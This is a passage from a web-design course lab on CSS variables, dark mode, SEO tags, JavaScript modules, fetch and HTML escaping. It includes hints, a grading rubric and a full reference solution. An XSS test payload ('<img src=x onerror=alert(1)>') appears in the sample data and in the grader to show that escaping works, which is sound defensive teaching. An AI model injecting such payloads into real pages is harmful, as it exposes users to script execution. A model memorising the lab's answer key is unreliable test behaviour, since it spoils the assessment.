<li><strong>B1.</strong> Declare six variables in <code>:root</code>: <code>--nen</code>, <code>--chu</code>, <code>--link</code>, <code>--nen-the</code>, <code>--nhan</code>, <code>--chu-nhan</code>; replace every hex code in the rules with <code>var(--name)</code>. The card's hex border <code>#d1d5db</code>: turn it into a variable or drop the border (the grader looks for hex codes left outside the variable declarations).</li>
<li><strong>B2.</strong> Add <code>color-scheme: light dark;</code> to <code>:root</code> (it tells the browser the page supports both modes, so scrollbars and form controls follow too) and a <code>@media (prefers-color-scheme: dark)</code> block that resets the variables for a dark background.</li>
<li><strong>B3.</strong> Choose colours so text/background is ≥ 4.5:1 (level AA of WCAG for normal text) in both modes. Do not pick by eye: use the little file <code>06a-thu-mau.mjs</code> below to test ONE colour pair before writing it into the CSS. A small hint: light greys such as <code>#888888</code> are the usual culprit.</li>
</ol>
<pre><code class="language-javascript"><span class="tok-comment">// 06a-thu-mau.mjs — try ONE colour pair before writing it into CSS. Run: node 06a-thu-mau.mjs "#888888" "#ffffff"</span>
import { tuongPhan } from './lib.mjs';

const [chu, nen] = process.argv.slice(2);
const t = tuongPhan(chu, nen);
console.log(&#96;&#36;{chu} trên &#36;{nen}: &#36;{t.toFixed(2)}:1 → &#36;{t &gt;= 4.5 ? 'ĐẠT' : 'TRƯỢT'} mức AA cho chữ thường (cần 4.5:1)&#96;);</code></pre>
<div class="out">#888888 trên #ffffff: 3.54:1 → TRƯỢT mức AA cho chữ thường (cần 4.5:1)
#595959 trên #ffffff: 7.00:1 → ĐẠT mức AA cho chữ thường (cần 4.5:1)</div>
<h4>Group C — SEO and sharing (revisit <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-4-seo-hieu-nang">A.4</a>; alt: <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">1.8</a>)</h4>
<ol>
<li><strong>C1.</strong> <code>&lt;html lang="vi"&gt;</code>; a <code>&lt;title&gt;</code> that says what the page really is (10–60 characters; "Home" is bad because every page could carry that name); a <code>&lt;meta name="description"&gt;</code> of 70–160 characters. These numbers are a rule of thumb, not a Google law — Google cuts by rendered text width, not by a fixed character count; the grader uses them as a yardstick for the lab.</li>
<li><strong>C2.</strong> Exactly one <code>&lt;h1&gt;</code>; turn the "click here" link into words that name the destination (screen-reader users often listen to a list of links, and a repeated "click here" is meaningless); give the banner a truly descriptive <code>alt</code>. Do not write <code>alt="banner"</code> just to pass — see the trap below.</li>
<li><strong>C3.</strong> Add <code>&lt;link rel="canonical"&gt;</code> (the page's official address), the four Open Graph tags <code>og:title</code>, <code>og:type</code>, <code>og:url</code>, <code>og:image</code> (image as an absolute URL), a <code>robots.txt</code> with a <code>Sitemap:</code> line, and a <code>sitemap.xml</code>. Use the fake domain <code>sach.example</code>: the <code>.example</code> ending is reserved for examples, so it never points to a real site.</li>
</ol>
<h4>Group D — modules, fetch, components (revisit <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">A.5</a>)</h4>
<ol>
<li><strong>D1.</strong> Rename <code>app.js</code> → <code>main.js</code>, load it with <code>&lt;script type="module" src="js/main.js"&gt;</code>; use <code>import</code>; replace every <code>var</code> with <code>const</code>/<code>let</code>. Add a one-line <code>package.json</code> <code>{ "type": "module" }</code> inside the site folder — only so Node knows the <code>.js</code> files are modules when the grader tries them out; browsers ignore this file.</li>
<li><strong>D2.</strong> Move the book array to <code>data/sach.json</code>; in <code>main.js</code> use <code>fetch('data/sach.json')</code>, check <code>res.ok</code> (fetch does NOT report an error for 404/500, you must check yourself), and handle all four states: loading / error / empty / has data.</li>
<li><strong>D3.</strong> Create <code>js/format.js</code> exporting <code>escapeHtml(text)</code> and <code>dinhDangGia(gia)</code> (45000 → <code>"45.000 ₫"</code>), and <code>js/sach-card.js</code> exporting <code>renderSach(s)</code>, which returns the HTML string of ONE book (already escaped). This is your first "component": it takes data and returns interface.</li>
</ol>
<div class="callout warn"><p>To <strong>see</strong> group D work in the browser you must serve the site over <code>http://</code> (file <code>04-serve.mjs</code> in the solution part) — modules and fetch do not work when you open the page by double-click (an address starting with <code>file://</code>). For the grader to score you, no server is needed.</p></div>

<div class="pitfall co-tieu-de"><p><strong>Trap — making the grader green instead of making the page good.</strong> Writing <code>alt="banner"</code>, stuffing the <code>description</code> with keywords, or adding colour variables yet still choosing glaring colours "just to pass B1" all raise the score while users gain nothing. The grader is only a rough ruler; the final judges are real readers and tools like Lighthouse. After each group, open the page by eye and in DevTools to see whether it is truly better. (Lesson A.4 said it: good SEO also means serving the reader.)</p></div>
<div class="pitfall co-tieu-de"><p><strong>Trap — double-clicking <code>index.html</code> and then seeing module/fetch errors.</strong> Opened through <code>file://</code>, the browser refuses to load modules and to fetch data — the Console reports a CORS error (the rule about sharing resources between origins) and the list stays empty. Your code is not wrong: run <code>node 04-serve.mjs 01-khoi-dau 18730</code> and open <code>http://127.0.0.1:18730/</code>.</p></div>

<h3>Hints — three layers, open one at a time</h3>
<p>Try first. If stuck, read layer 1; still stuck, go to layer 2, then 3.</p>
<h4>Layer 1 — a direction to think</h4>
<ul>
<li>A: ask "at which step of the 6-step pipeline does this fault happen?" — a script blocks at the HTML-reading step; <code>left</code> triggers layout; images without size make the layout shift.</li>
<li>B: every colour needs a NAME by role (background, text, link…), not by value.</li>
<li>C: open each <code>LỖI</code> line of the grader — it tells you what is missing, you only add it.</li>
<li>D: split by "job": fetch data / format / draw one book / assemble the whole list.</li>
</ul>
<h4>Layer 2 — the concrete tool</h4>
<ul>
<li>A: <code>defer</code>; <code>transform: translateX(…)</code>; <code>width</code>/<code>height</code> are HTML attributes, written as plain numbers without "px".</li>
<li>B: <code>:root { --nen: …; }</code> then <code>background: var(--nen)</code>; dark mode is one block <code>@media (prefers-color-scheme: dark) { :root { … } }</code> that only resets variable values.</li>
<li>C: <code>&lt;meta property="og:title" content="…"&gt;</code> (use <code>property</code>, not <code>name</code>); <code>robots.txt</code> needs a <code>User-agent: *</code> line and a <code>Sitemap:</code> line with an absolute URL.</li>
<li>D: <code>String(text).replace(/[&amp;&lt;&gt;"']/g, fn)</code> with a lookup table from character to entity; <code>Number(gia).toLocaleString('vi-VN')</code> gives "45.000", then append <code>' ₫'</code> (an ordinary space and the dong sign).</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Trap — D3 still fails although the price "looks identical".</strong> <code>Intl.NumberFormat('vi-VN', { style: 'currency', currency: 'VND' })</code> also prints "45.000 ₫", but the space before ₫ is U+00A0 (a non-breaking space), not the ordinary space U+0020, so the grader's <code>===</code> comparison returns <code>false</code>. In this lab use <code>toLocaleString('vi-VN') + ' ₫'</code>, not the <code>currency</code> style. Run for real on Node 26:</p></div>
<pre><code class="language-javascript">const a = new Intl.NumberFormat('vi-VN', { style: 'currency', currency: 'VND' }).format(45000);
const b = Number(45000).toLocaleString('vi-VN') + ' ₫';
console.log(a);
console.log(b);
console.log(a === b);
console.log(a.charCodeAt(a.length - 2), b.charCodeAt(b.length - 2));</code></pre>
<div class="out">45.000 ₫
45.000 ₫
false
160 32</div>
<h4>Layer 3 — close to the solution</h4>
<ul>
<li>A: <code>@keyframes truot { from { transform: translateX(0); } to { transform: translateX(40px); } }</code>.</li>
<li>B: light: <code>--chu: #1f2937</code> on <code>--nen: #ffffff</code>; dark: <code>--chu: #e5e7eb</code> on <code>--nen: #111827</code>; light link <code>#1d4ed8</code>, dark link <code>#93c5fd</code>.</li>
<li>C: a title shaped like "Site name — what it does for whom"; a description of one sentence naming the benefit and a few topics; the sitemap has one <code>&lt;url&gt;&lt;loc&gt;…&lt;/loc&gt;&lt;/url&gt;</code> element per page.</li>
<li>D: <code>renderSach</code> returns <code>&#96;&lt;li class="the"&gt;&lt;h3&gt;&#36;{escapeHtml(s.ten)}&lt;/h3&gt;…&lt;/li&gt;&#96;</code>; <code>renderDanhSach</code> is <code>danhSach.map(renderSach).join('')</code>.</li>
</ul>

<h3>Grading rubric (10 points total)</h3>
<table><thead><tr><th>Criterion</th><th>Points</th><th>Done when</th></tr></thead><tbody>
<tr><td>Automatic grader</td><td>6</td><td>each passing check earns 0.5 points; 12/12 earns the full 6</td></tr>
<tr><td>Fix log (<code>docs/nhat-ky.md</code>)</td><td>2</td><td>each group A–D has: symptom seen in DevTools → cause → fix → re-measured score</td></tr>
<tr><td>Browser evidence</td><td>1</td><td>2 screenshots: Console before (red errors) and after (clean); or Lighthouse before/after</td></tr>
<tr><td>Routine</td><td>1</td><td>one commit per group with a clear message; the grader untouched; alt/description written for real, not just to pass</td></tr>
</tbody></table>

<h3>✅ Reference solution (read only after you finish)</h3>
<p>Open this part only when your grader is green, to compare approaches. Here is the whole <code>02-loi-giai</code> site (the banner image stays the same as in the starter).</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html lang="vi"&gt;
&lt;head&gt;
&lt;meta charset="utf-8"&gt;
&lt;meta name="viewport" content="width=device-width, initial-scale=1"&gt;
&lt;title&gt;Chợ sách cũ Hoà Lạc — mua bán giáo trình sinh viên&lt;/title&gt;
&lt;meta name="description" content="Nơi sinh viên Hoà Lạc đăng bán và tìm mua giáo trình cũ giá mềm: lập trình web, cấu trúc dữ liệu, cơ sở dữ liệu và nhiều môn khác."&gt;
&lt;link rel="canonical" href=&quot;https://sach.example/&quot;&gt;
&lt;meta property="og:title" content="Chợ sách cũ Hoà Lạc"&gt;
&lt;meta property="og:type" content="website"&gt;
&lt;meta property="og:url" content="https://sach.example/"&gt;
&lt;meta property="og:image" content="https://sach.example/img/chia-se.png"&gt;
&lt;meta property="og:description" content="Mua bán giáo trình cũ giữa sinh viên, giá mềm."&gt;
&lt;link rel="stylesheet" href="css/style.css"&gt;
&lt;script type="module" src="js/main.js"&gt;&lt;/script&gt;
&lt;/head&gt;
&lt;body&gt;
&lt;header&gt;
  &lt;h1&gt;Chợ sách cũ Hoà Lạc&lt;/h1&gt;
&lt;/header&gt;
&lt;main&gt;
  &lt;img src="img/banner.svg" width="1200" height="400" alt="Một dãy sách nhiều màu xếp trên giá gỗ"&gt;
  &lt;p class="moi"&gt;Mới: đăng sách miễn phí. Xem &lt;a href="#ds"&gt;danh sách sách đang có&lt;/a&gt;.&lt;/p&gt;
  &lt;h2&gt;Sách đang có&lt;/h2&gt;
  &lt;p id="trang-thai" role="status"&gt;&lt;/p&gt;
  &lt;ul id="ds"&gt;&lt;/ul&gt;
&lt;/main&gt;
&lt;/body&gt;
&lt;/html&gt;</code></pre>
<pre><code class="language-css">:root {
  color-scheme: light dark;
  --nen: #ffffff;
  --chu: #1f2937;
  --link: #1d4ed8;
  --nen-the: #f3f4f6;
  --nhan: #1d4ed8;
  --chu-nhan: #ffffff;
}
@media (prefers-color-scheme: dark) {
  :root {
    --nen: #111827;
    --chu: #e5e7eb;
    --link: #93c5fd;
    --nen-the: #1f2937;
    --nhan: #1e3a8a;
    --chu-nhan: #ffffff;
  }
}
body { font-family: sans-serif; background: var(--nen); color: var(--chu); margin: 0; }
header { background: var(--nhan); color: var(--chu-nhan); padding: 16px; }
a { color: var(--link); }
main { max-width: 720px; margin: 0 auto; padding: 16px; }
img { max-width: 100%; height: auto; }
ul { list-style: none; padding: 0; display: grid; gap: 12px; }
.the { background: var(--nen-the); padding: 12px; border-radius: 8px; }
.moi { animation: truot 2s infinite alternate; }
@keyframes truot {
  from { transform: translateX(0); }
  to { transform: translateX(40px); }
}
@media (prefers-reduced-motion: reduce) {
  .moi { animation: none; }
}</code></pre>
<p>Three JavaScript files — one job each. Notice that <code>escapeHtml</code> is a pure function (it touches no DOM) so Node can run it, and the grader exploits that to test for real:</p>
<pre><code class="language-javascript">const THAY = { '&amp;': '&amp;amp;', '&lt;': '&amp;lt;', '&gt;': '&amp;gt;', '"': '&amp;quot;', "'": '&amp;#39;' };

<span class="tok-comment">// escape the 5 special HTML characters so data stays plain text and never becomes a tag</span>
export function escapeHtml(text) {
  return String(text).replace(/[&amp;&lt;&gt;"']/g, (c) =&gt; THAY[c]);
}

<span class="tok-comment">// 45000 -&gt; "45.000 ₫" (dot as the thousands separator, Vietnamese style)</span>
export function dinhDangGia(gia) {
  return Number(gia).toLocaleString('vi-VN') + ' ₫';
}</code></pre>
<pre><code class="language-javascript">import { escapeHtml, dinhDangGia } from './format.js';

<span class="tok-comment">// one "component": takes data, returns HTML — reused for every book</span>
export function renderSach(s) {
  return &#96;&lt;li class="the"&gt;&lt;h3&gt;&#36;{escapeHtml(s.ten)}&lt;/h3&gt;&lt;p&gt;&#36;{dinhDangGia(s.gia)} · người bán: &#36;{escapeHtml(s.nguoiBan)}&lt;/p&gt;&lt;/li&gt;&#96;;
}

export function renderDanhSach(danhSach) {
  return danhSach.map(renderSach).join('');
}</code></pre>
<pre><code class="language-javascript">import { renderDanhSach } from './sach-card.js';

const ds = document.getElementById('ds');
const trangThai = document.getElementById('trang-thai');

<span class="tok-comment">// all 4 states: loading, error, empty, has data</span>
async function tai() {
  trangThai.textContent = 'Đang tải…';
  try {
    const res = await fetch('data/sach.json');
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const sach = await res.json();
    if (sach.length === 0) {
      trangThai.textContent = 'Chưa có sách nào.';
      return;
    }
    ds.innerHTML = renderDanhSach(sach);
    trangThai.textContent = '';
  } catch (loi) {
    trangThai.textContent = 'Không tải được danh sách. Thử lại sau.';
    console.error(loi);
  }
}

tai();</code></pre>
<p>The data, <code>robots.txt</code>, <code>sitemap.xml</code> and <code>package.json</code>:</p>
<pre><code class="language-json">[
  { "ten": "Nhập môn lập trình web", "gia": 45000, "nguoiBan": "Minh" },
  { "ten": "Cấu trúc dữ liệu &amp; giải thuật", "gia": 60000, "nguoiBan": "Lan" },
  { "ten": "&lt;img src=x onerror=alert(1)&gt;", "gia": 1000, "nguoiBan": "Kẻ lạ" }
]</code></pre>
<pre><code class="language-text">User-agent: *
Allow: /

Sitemap: https://sach.example/sitemap.xml</code></pre>
<pre><code class="language-json">{ "type": "module" }</code></pre>
<pre><code class="language-html">&lt;?xml version="1.0" encoding="UTF-8"?&gt;
&lt;urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"&gt;
  &lt;url&gt;&lt;loc&gt;https://sach.example/&lt;/loc&gt;&lt;/url&gt;
&lt;/urlset&gt;</code></pre>
<p>Run the grader on the solution:</p>
<pre><code class="language-bash">node 03-kiem.mjs 02-loi-giai</code></pre>
<div class="out">Chấm thư mục: 02-loi-giai
== Nhóm A — đường render (bài A.2)
ĐẠT A1 mọi &lt;script src&gt; có defer hoặc type="module" — 0/1 script chặn parser
ĐẠT A2 @keyframes không đổi thuộc tính gây layout (left/top/width/height/margin)
ĐẠT A3 mọi &lt;img&gt; có width+height; ảnh đầu trang không lazy — 0/1 ảnh thiếu kích thước; ảnh đầu lazy: không
== Nhóm B — CSS hiện đại (bài A.3)
ĐẠT B1 màu đi qua biến CSS (không còn mã hex ngoài chỗ khai biến) — 0 dòng còn hex trần, 6 lần dùng var(--…)
ĐẠT B2 có chế độ tối: color-scheme + @media (prefers-color-scheme: dark)
ĐẠT B3 tương phản chữ ≥ 4.5:1 ở cả hai chế độ (3 cặp màu) — cặp thấp nhất 6.70:1
== Nhóm C — SEO và chia sẻ (bài A.4)
ĐẠT C1 lang + title cụ thể (10–60 ký tự) + description (70–160 ký tự) — lang có, title 50 ký tự, description 130 ký tự
ĐẠT C2 đúng 1 h1, chữ liên kết có nghĩa, mọi ảnh có alt không rỗng — 1 h1, 0 liên kết chữ xấu, 0 ảnh thiếu alt
ĐẠT C3 canonical + 4 thẻ Open Graph (ảnh URL tuyệt đối) + robots.txt + sitemap.xml — canonical có; OG thiếu: không; robots ổn; sitemap ổn
== Nhóm D — module, fetch, thành phần (bài A.5)
ĐẠT D1 main.js nạp bằng type="module", có import, không còn var — module ổn; tệp còn var: không
ĐẠT D2 dữ liệu ở data/sach.json hợp lệ; main.js dùng fetch và kiểm res.ok — json hợp lệ; fetch có; .ok có
ĐẠT D3 renderSach thoát HTML của tên sách; dinhDangGia(45000) = "45.000 ₫" — tên độc được thoát: có; dinhDangGia(45000) = "45.000 ₫"
Điểm: 12/12</div>
<h4>Why the solution is built this way</h4>
<ul>
<li><strong>One file, one job.</strong> <code>format.js</code> knows nothing about books; <code>sach-card.js</code> knows nothing about the page; only <code>main.js</code> touches the DOM and the network. So the first two files run under Node and are easy to test.</li>
<li><strong>Escape in exactly one place.</strong> Every piece of text coming from data passes through <code>escapeHtml</code> before it sits in an HTML string — forget one spot and you have a hole. Another way that needs no escaping is to build elements with <code>createElement</code> and assign <code>textContent</code> (lesson 3.7).</li>
<li><strong>Colour variables by role.</strong> Switching the look to dark mode is just resetting six values in one block, touching no other rule.</li>
<li><strong>High priority for the first image.</strong> It has a size (no jump), it is not lazy (no delay); images further down the page are the ones that should be lazy.</li>
</ul>
<p>One last way to SEE it: run the server trial and two demos (real runs):</p>
<pre><code class="language-bash">node 05-thu-may-chu.mjs
node 07-render-demo.mjs
node 06-tuong-phan.mjs</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// 04-serve.mjs — a tiny static server, NO package to install. Modules and fetch do not work when you double-click a file (file://),</span>
<span class="tok-comment">// so the site must be served over http://.</span>
<span class="tok-comment">// Run:  node 04-serve.mjs 02-loi-giai 18730     (site folder, port) — stop with Ctrl+C</span>
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';

const KIEU = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript; charset=utf-8', '.css': 'text/css; charset=utf-8',
  '.json': 'application/json; charset=utf-8', '.svg': 'image/svg+xml', '.txt': 'text/plain; charset=utf-8', '.xml': 'application/xml; charset=utf-8' };

export function batDau(thuMuc, cong) {
  const goc = path.resolve(thuMuc);
  const may = http.createServer((req, res) =&gt; {
    const duong = decodeURIComponent(new URL(req.url, 'http://localhost').pathname);
    const tep = path.normalize(path.join(goc, duong === '/' ? '/index.html' : duong));
    const hopLe = tep.startsWith(goc + path.sep) &amp;&amp; fs.existsSync(tep) &amp;&amp; fs.statSync(tep).isFile();
    if (!hopLe) { res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' }); res.end('Không có tệp này'); return; }
    res.writeHead(200, { 'Content-Type': KIEU[path.extname(tep)] ?? 'application/octet-stream' });
    fs.createReadStream(tep).pipe(res);
  });
  return new Promise((xong) =&gt; may.listen(cong, '127.0.0.1', () =&gt; xong(may)));
}

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  const cong = Number(process.argv[3] ?? 18730);
  await batDau(process.argv[2] ?? '.', cong);
  console.log(&#96;Mở trình duyệt: http://127.0.0.1:&#36;{cong}/   (Ctrl+C để dừng)&#96;);
}</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// 05-thu-may-chu.mjs — start the server on port 18731, "play the browser" and ask for a few paths, print status code and Content-Type, then stop.</span>
import { batDau } from './04-serve.mjs';

const may = await batDau('02-loi-giai', 18731);
for (const duong of ['/', '/js/main.js', '/data/sach.json', '/css/style.css', '/robots.txt', '/data/khong-co.json']) {
  const r = await fetch('http://127.0.0.1:18731' + duong);
  console.log(String(r.status), duong.padEnd(22), r.headers.get('content-type'));
}
const r = await fetch('http://127.0.0.1:18731/data/sach.json');
const sach = await r.json();
console.log('fetch + .json() cho', sach.length, 'quyển; quyển đầu:', sach[0].ten);
may.close();</code></pre>
<div class="out">200 /                      text/html; charset=utf-8
200 /js/main.js            text/javascript; charset=utf-8
200 /data/sach.json        application/json; charset=utf-8
200 /css/style.css         text/css; charset=utf-8
200 /robots.txt            text/plain; charset=utf-8
404 /data/khong-co.json    text/plain; charset=utf-8
fetch + .json() cho 3 quyển; quyển đầu: Nhập môn lập trình web</div>
<p>Two lines are worth noticing: <code>/js/main.js</code> is served as <code>text/javascript</code> (the browser demands exactly this type before it loads a module), and a path that does not exist returns <code>404</code> — which is exactly what <code>res.ok</code> in <code>main.js</code> will catch.</p>
<pre><code class="language-javascript"><span class="tok-comment">// 07-render-demo.mjs — the same "poisoned" data row drawn two ways: string concatenation (starter) and renderSach with HTML escaping (solution).</span>
import fs from 'node:fs';
import { renderDanhSach } from './02-loi-giai/js/sach-card.js';

const sach = JSON.parse(fs.readFileSync('02-loi-giai/data/sach.json', 'utf8'));
const doc = sach[2];
console.log('dữ liệu độc  :', doc.ten);
console.log('nối chuỗi    : &lt;li&gt;' + doc.ten + ' — ' + doc.gia + 'đ — ' + doc.nguoiBan + '&lt;/li&gt;');
console.log('có thoát HTML:', renderDanhSach([doc]));
console.log('--- cả danh sách ---');
for (const dong of renderDanhSach(sach).split('&lt;/li&gt;').filter(Boolean)) console.log(dong + '&lt;/li&gt;');</code></pre>
<div class="out">dữ liệu độc  : &lt;img src=x onerror=alert(1)&gt;
nối chuỗi    : &lt;li&gt;&lt;img src=x onerror=alert(1)&gt; — 1000đ — Kẻ lạ&lt;/li&gt;
có thoát HTML: &lt;li class="the"&gt;&lt;h3&gt;&amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/h3&gt;&lt;p&gt;1.000 ₫ · người bán: Kẻ lạ&lt;/p&gt;&lt;/li&gt;
--- cả danh sách ---
&lt;li class="the"&gt;&lt;h3&gt;Nhập môn lập trình web&lt;/h3&gt;&lt;p&gt;45.000 ₫ · người bán: Minh&lt;/p&gt;&lt;/li&gt;
&lt;li class="the"&gt;&lt;h3&gt;Cấu trúc dữ liệu &amp;amp; giải thuật&lt;/h3&gt;&lt;p&gt;60.000 ₫ · người bán: Lan&lt;/p&gt;&lt;/li&gt;
&lt;li class="the"&gt;&lt;h3&gt;&amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/h3&gt;&lt;p&gt;1.000 ₫ · người bán: Kẻ lạ&lt;/p&gt;&lt;/li&gt;</div>
<p>The line starting with <code>nối chuỗi</code> (string glue) is how the starter does it: the <code>&lt;img onerror&gt;</code> tag stays intact and will run. The line starting with <code>có thoát HTML</code> (escaped): <code>&lt;</code> became <code>&amp;lt;</code>, so the browser shows the text <code>&lt;img src=x…&gt;</code> as a strange name and runs nothing. Finally, the contrast ratios:</p>
<pre><code class="language-javascript"><span class="tok-comment">// 06-tuong-phan.mjs — print the contrast ratio of colour pairs: the STARTER (hard-coded in CSS) and the SOLUTION (CSS variables).</span>
import { tuongPhan } from './lib.mjs';

const cap = [
  ['khởi đầu: chữ #888888 trên nền #ffffff', '#888888', '#ffffff'],
  ['khởi đầu: link #6b9bff trên nền #ffffff', '#6b9bff', '#ffffff'],
  ['khởi đầu: chữ #aac4f5 trên thanh #3b6fd8', '#aac4f5', '#3b6fd8'],
  ['sáng: --chu #1f2937 trên --nen #ffffff', '#1f2937', '#ffffff'],
  ['sáng: --link #1d4ed8 trên --nen #ffffff', '#1d4ed8', '#ffffff'],
  ['sáng: --chu-nhan #ffffff trên --nhan #1d4ed8', '#ffffff', '#1d4ed8'],
  ['tối: --chu #e5e7eb trên --nen #111827', '#e5e7eb', '#111827'],
  ['tối: --link #93c5fd trên --nen #111827', '#93c5fd', '#111827'],
  ['tối: --chu-nhan #ffffff trên --nhan #1e3a8a', '#ffffff', '#1e3a8a'],
];
for (const [ten, a, b] of cap) {
  const t = tuongPhan(a, b);
  console.log(ten.padEnd(48), t.toFixed(2).padStart(5) + ':1', t &gt;= 4.5 ? 'ĐẠT' : 'TRƯỢT');
}</code></pre>
<div class="out">khởi đầu: chữ #888888 trên nền #ffffff            3.54:1 TRƯỢT
khởi đầu: link #6b9bff trên nền #ffffff           2.71:1 TRƯỢT
khởi đầu: chữ #aac4f5 trên thanh #3b6fd8          2.68:1 TRƯỢT
sáng: --chu #1f2937 trên --nen #ffffff           14.68:1 ĐẠT
sáng: --link #1d4ed8 trên --nen #ffffff           6.70:1 ĐẠT
sáng: --chu-nhan #ffffff trên --nhan #1d4ed8      6.70:1 ĐẠT
tối: --chu #e5e7eb trên --nen #111827            14.33:1 ĐẠT
tối: --link #93c5fd trên --nen #111827            9.84:1 ĐẠT
tối: --chu-nhan #ffffff trên --nhan #1e3a8a      10.36:1 ĐẠT</div>
<p>All three lines that start with <code>khởi đầu</code> (starter) are below 4.5:1 — exactly why users complained that the grey text is hard to read. To finish, open the solution in the browser and confirm it yourself: run <code>node 04-serve.mjs 02-loi-giai 18730</code>, open <code>http://127.0.0.1:18730/</code>. You should see three books, the third showing the literal text <code>&lt;img src=x onerror=alert(1)&gt;</code> as its title and NO dialog; the Console tab is free of errors; the Network tab lists <code>main.js</code>, <code>sach-card.js</code>, <code>format.js</code> and <code>sach.json</code>. Switch your operating system to dark mode and the page background follows at once.</p>

<h3>🚀 Stretch challenges (for those who want to go further)</h3>
<ul>
<li>Write <code>sach-card.test.mjs</code> using <code>node:test</code> and <code>node:assert</code> (built into Node, no package to install) to test <code>escapeHtml</code> with all five special characters; run it with <code>node --test</code>.</li>
<li>Add a manual light/dark toggle button (store the choice in <code>localStorage</code>) and re-check B3 for both modes.</li>
<li>Use a container query (lesson A.3) so the book cards switch from one column to two based on the width of their <em>container</em>, not of the window.</li>
<li>Run Lighthouse (lesson <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-5-thu-nghiem-kiem-tra">4.5</a>) on the starter and on the solution while served through the server; compare the findings one by one. Scores differ from machine to machine — watch the direction of change and the individual items, do not chase one number.</li>
<li>Put the solution on GitHub Pages (lesson <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">1.8</a>), replace <code>sach.example</code> with the real address, make a real PNG/JPG share image for <code>og:image</code> (PNG or JPG is the usual choice, not SVG), then paste the link into Zalo/Facebook and look at the preview card.</li>
</ul>

<h3>🛠 Project milestone — upgrade your running project</h3>
<p>By now the project you chose in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d0-4-bat-dau-tai-day">lesson 0.4</a> is a multi-page, responsive website with JavaScript. This milestone lifts it from "it runs" to "it can be trusted": you apply the lab's four groups to YOUR OWN project. The milestone applies to the topic you registered; a self-chosen topic follows the general requirements — if one does not fit, write in the README which part of your topic practises that skill instead.</p>
<p>The grader was written for the sample site, so for your project make a <strong>copy</strong> named <code>03-kiem-du-an.mjs</code> and keep the original untouched. Put the copy next to <code>lib.mjs</code> (it <code>import</code>s that file). In the project folder add a <code>package.json</code> containing <code>{ "type": "module" }</code>.</p>
<div class="callout warn"><p><strong>The argument is a FOLDER, not a file name:</strong> <code>node 03-kiem-du-an.mjs path-to-project</code>. Groups A–C always read <code>index.html</code>, <code>css/style.css</code>, <code>robots.txt</code> and <code>sitemap.xml</code> inside that folder (group D also reads <code>js/</code> and <code>data/</code>). To grade another page, edit <code>doc('index.html')</code> in the copy (or copy that page to <code>index.html</code> inside a copy of the folder).</p></div>
<p>Groups A–C do not fit every project automatically either. Three conditions often make you fail:</p>
<ul>
<li><strong>A1</strong> fails if the page has no <code>&lt;script src&gt;</code> tag at all, even when the page needs no JavaScript.</li>
<li><strong>B1</strong> requires at least 6 uses of <code>var(--</code> in <code>css/style.css</code> (and no hex left outside variable declarations).</li>
<li><strong>B3</strong> requires exactly the variable names <code>--chu</code>, <code>--nen</code>, <code>--link</code>, <code>--chu-nhan</code>, <code>--nhan</code>, with 6-digit hex values (<code>#1f2937</code>, not <code>#fff</code> or <code>rgb()</code>).</li>
</ul>
<p>A condition that does not suit your project may be recorded as an <strong>exception in the README</strong>: the check code, the reason, and how you verified it yourself.</p>
<p><strong>Group D</strong> needs more than renaming files and functions. D2 also requires every item to have <code>ten</code>, <code>gia</code> (a number) and <code>nguoiBan</code>; D3 calls your drawing function with exactly those three fields and requires <code>dinhDangGia</code>. A portfolio or club site has no price, so it will always fail unless you edit: the <code>okDuLieu</code> condition, the test object in D3, and remove the price check. Example for a portfolio (data has <code>ten</code>, <code>moTa</code>; also change <code>data/sach.json</code> to <code>data/du-an.json</code>):</p>
<pre><code class="language-javascript">// D2 — okDuLieu
const okDuLieu = Array.isArray(mang) &amp;&amp; mang.length &gt; 0 &amp;&amp; mang.every((s) =&gt; typeof s.ten === 'string' &amp;&amp; typeof s.moTa === 'string');

// D3 — inside the try block: no dinhDangGia because this topic has no price
const { renderDuAn } = await import(pathToFileURL(path.join(goc, 'js/the-du-an.js')).href);
const kq = renderDuAn({ ten: '&lt;img src=x onerror=alert(1)&gt;', moTa: 'A' });
okD3 = !kq.includes('&lt;img') &amp;&amp; kq.includes('&amp;lt;img');
chiTietD3 = &#96;poisoned name escaped: &#36;{okD3}&#96;;</code></pre>
<p>Keep <code>js/format.js</code> so that <code>the-du-an.js</code> can import <code>escapeHtml</code>; <code>main.js</code> keeps its name.</p>
<h3>✅ Required</h3>
<ol>
<li><strong>Measure first:</strong> run the grader (your copy) on the project and save the raw output to <code>docs/truoc.txt</code>; run Lighthouse (Chrome DevTools → Lighthouse tab) and take a screenshot of the result.</li>
<li><strong>Group A:</strong> on every page: script <code>defer</code> or module; every image has <code>width</code>/<code>height</code>; the first image is not lazy; animations (if any) use only <code>transform</code>/<code>opacity</code>.</li>
<li><strong>Group B:</strong> the main colours of the project become CSS variables; there is a dark mode; every text/background pair is ≥ 4.5:1 (measured with <code>tuongPhan</code>).</li>
<li><strong>Group C:</strong> every page has its OWN <code>title</code> and <code>description</code>, one <code>h1</code>, canonical, Open Graph tags; there is a <code>robots.txt</code> and a <code>sitemap.xml</code> listing every page.</li>
<li><strong>Group D:</strong> move at least ONE list of the topic (see the table) into JSON, fetch it (all 4 states), and draw it with a "component" function that escapes HTML.</li>
<li><strong>Log:</strong> <code>docs/nang-cap.md</code> has a before/after table per group (grader score, Console screenshot, Lighthouse notes) and a paragraph "what surprised me".</li>
<li><strong>Git:</strong> at least 4 commits (one per group), plus <code>docs/sau.txt</code>, the grader output after the fixes.</li>
</ol>
<h3>⭐ Stretch (optional)</h3>
